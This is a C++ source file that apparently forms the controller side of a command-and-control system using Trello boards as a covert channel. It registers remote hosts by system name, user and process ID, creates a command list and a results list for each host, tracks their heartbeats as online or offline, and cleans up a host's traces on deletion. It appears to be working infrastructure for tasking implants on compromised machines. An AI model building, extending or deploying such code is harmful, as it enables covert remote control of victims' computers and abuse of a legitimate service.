#include "devices.h"
#include "../config.h"
#include "../common/http_utils.h"
#include "../common/trello_api.h"

#include <iostream>
#include <ctime>
#include <vector>
#include <map>

std::map<std::string, Device> devices;

void NewMachineRegistrations() {
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) {
        std::cout << "[-] Failed to fetch registration cards or list empty.\n";
        return;
    }

    auto cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    auto cardNames = JsonExtractArrayStrings(cardsJson, "name");
    auto cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    for (size_t i = 0; i < cardIds.size(); ++i) {
        std::string combined = cardNames[i];
        size_t first  = combined.find('|');
        size_t second = combined.find('|', first + 1);
        if (first == std::string::npos || second == std::string::npos) {
            std::cout << "[-] Skipping card with invalid name format: " << combined << std::endl;
            continue;
        }

        std::string sysName  = combined.substr(0, first);
        std::string userName = combined.substr(first + 1, second - first - 1);
        std::string pid      = combined.substr(second + 1);
        std::string deviceKey = combined;

        if (devices.find(deviceKey) != devices.end()) {
            continue;
        }

        std::string desc = UnescapeJson(cardDescs[i]);
        std::cout << "desc: " << desc << std::endl;

        std::string cmdListId, resListId;
        bool alreadyRegistered = false;

        if (!desc.empty()) {
            auto extractId = [&](const std::string& key) -> std::string {
                std::string search = "\"" + key + "\":\"";
                size_t pos = desc.find(search);
                if (pos == std::string::npos) return "";
                pos += search.length();
                size_t end = desc.find("\"", pos);
                if (end == std::string::npos) return "";
                return desc.substr(pos, end - pos);
            };

            cmdListId = extractId("cmdListId");
            resListId = extractId("resListId");
            std::cout << "cmdListId: " << cmdListId << std::endl;
            std::cout << "resListId: " << resListId << std::endl;
            if (!cmdListId.empty() && !resListId.empty()) {
                alreadyRegistered = true;
            }
        }

        if (alreadyRegistered) {
            std::cout << "[*] Device already registered: " << deviceKey << std::endl;
            Device t;
            t.systemName = sysName;
            t.userName   = userName;
            t.pid        = pid;
            t.cmdListId  = cmdListId;
            t.resListId  = resListId;
            devices[deviceKey] = t;
            continue;
        }

        std::cout << "[*] New device registration: " << deviceKey << std::endl;

        std::string cmdListName = sysName + ":" + userName + ":" + pid + ":Commands";
        std::string resListName = sysName + ":" + userName + ":" + pid + ":Results";
        cmdListId = CreateTrelloList(BOARD_ID, cmdListName);
        resListId = CreateTrelloList(BOARD_ID, resListName);

        if (cmdListId.empty() || resListId.empty()) {
            std::cerr << "[-] Failed to create lists for " << deviceKey << ". Skipping.\n";
            continue;
        }

        Device t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = cmdListId;
        t.resListId  = resListId;
        devices[deviceKey] = t;

        std::string newDesc = "{\"cmdListId\":\"" + cmdListId + "\",\"resListId\":\"" + resListId + "\"}";
        std::string putPath = "/1/cards/" + cardIds[i] + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + JsonEscape(newDesc) + "\"}";
        std::string putResp = HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[+] Updated card " << cardIds[i]
                  << " description with list IDs. Response: " << putResp << std::endl;
    }
}

void DiscoverExistingDevices() {
    devices.clear();
    std::string boardPath = "/1/boards/" + BOARD_ID + "/lists";
    std::wstring wBoardPath = BuildPath(boardPath);
    std::string listsJson = HttpGet(L"api.trello.com", wBoardPath.c_str());
    if (listsJson.empty()) {
        std::cout << "[-] Failed to fetch board lists.\n";
        return;
    }

    auto ids   = JsonExtractArrayStrings(listsJson, "id");
    auto names = JsonExtractArrayStrings(listsJson, "name");

    std::string statusListPath = "/1/lists/" + STATUS_LIST_ID +
        "/cards?filter=open&fields=name,desc,dateLastActivity";
    std::wstring wStatusListPath = BuildPath(statusListPath);
    std::string statusCardsJson = HttpGet(L"api.trello.com", wStatusListPath.c_str());

    struct DeviceStatus {
        std::string status;
        std::string lastHeartbeat;
    };
    std::map<std::string, DeviceStatus> statusMap;

    if (!statusCardsJson.empty()) {
        auto statusCardNames = JsonExtractArrayStrings(statusCardsJson, "name");
        auto statusCardDescs = JsonExtractArrayStrings(statusCardsJson, "desc");
        auto statusCardActivities = JsonExtractArrayStrings(statusCardsJson, "dateLastActivity");

        std::vector<time_t> heartbeatTimes(statusCardNames.size(), 0);
        time_t newestHeartbeat = 0;
        for (size_t i = 0; i < statusCardNames.size(); ++i) {
            time_t heartbeatTime = 0;

            if (i < statusCardActivities.size() && !statusCardActivities[i].empty()) {
                heartbeatTime = ParseTrelloDate(statusCardActivities[i]);
            }
            if (heartbeatTime == 0 && i < statusCardDescs.size() && !statusCardDescs[i].empty()) {
                try {
                    heartbeatTime = static_cast<time_t>(std::stoll(statusCardDescs[i]));
                } catch (...) {
                    heartbeatTime = 0;
                }
            }
            heartbeatTimes[i] = heartbeatTime;
            if (heartbeatTime > newestHeartbeat) {
                newestHeartbeat = heartbeatTime;
            }
        }

        time_t now = time(nullptr);
        for (size_t i = 0; i < statusCardNames.size(); ++i) {
            time_t heartbeatTime = heartbeatTimes[i];
            DeviceStatus ts;
            if (heartbeatTime == 0) {
                ts.status = "Offline";
                ts.lastHeartbeat = "Never";
            } else {
                double ageVsNow = difftime(now, heartbeatTime);
                double ageVsNewest = (newestHeartbeat > 0)
                    ? difftime(newestHeartbeat, heartbeatTime) : 0;
                if (ageVsNow > HEARTBEAT_TIMEOUT || ageVsNewest > HEARTBEAT_TIMEOUT) {
                    ts.status = "Offline";
                } else {
                    ts.status = "Online";
                }
                ts.lastHeartbeat = FormatUtcTime(heartbeatTime);
            }
            statusMap[statusCardNames[i]] = ts;
        }
    }

    for (size_t i = 0; i < ids.size(); ++i) {
        const std::string& name = names[i];
        size_t pos = name.rfind(":Commands");
        if (pos == std::string::npos || pos == 0) continue;

        std::string baseName = name.substr(0, pos);
        std::string resListName = baseName + ":Results";
        std::string resListId;
        for (size_t j = 0; j < ids.size(); ++j) {
            if (names[j] == resListName) {
                resListId = ids[j];
                break;
            }
        }
        if (resListId.empty()) continue;

        size_t first  = baseName.find(':');
        size_t second = baseName.find(':', first + 1);
        if (first == std::string::npos || second == std::string::npos) continue;

        std::string sysName  = baseName.substr(0, first);
        std::string userName = baseName.substr(first + 1, second - first - 1);
        std::string pid      = baseName.substr(second + 1);
        std::string deviceKey = sysName + "|" + userName + "|" + pid;

        auto statusIt = statusMap.find(deviceKey);
        if (statusIt == statusMap.end()) continue;

        Device t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = ids[i];
        t.resListId  = resListId;
        t.activeStatus = statusIt->second.status;
        t.lastHeartbeat = statusIt->second.lastHeartbeat;
        devices[deviceKey] = t;

        std::cout << "[*] Active device: " << deviceKey
                  << " (status: " << t.activeStatus << ")"
                  << " (last heartbeat: " << t.lastHeartbeat << ")\n";
    }

    std::cout << "[*] Total active devices: " << devices.size() << std::endl;
}

bool DeleteDevice(const Device& t, const std::string& deviceKey) {
    DeleteAllCardsInList(t.cmdListId);
    DeleteAllCardsInList(t.resListId);
    ArchiveList(t.cmdListId);
    ArchiveList(t.resListId);
    DeleteCardByNameInList(STATUS_LIST_ID, deviceKey);
    DeleteCardByNameInList(RESULTS_LIST_ID, deviceKey);
    return true;
}
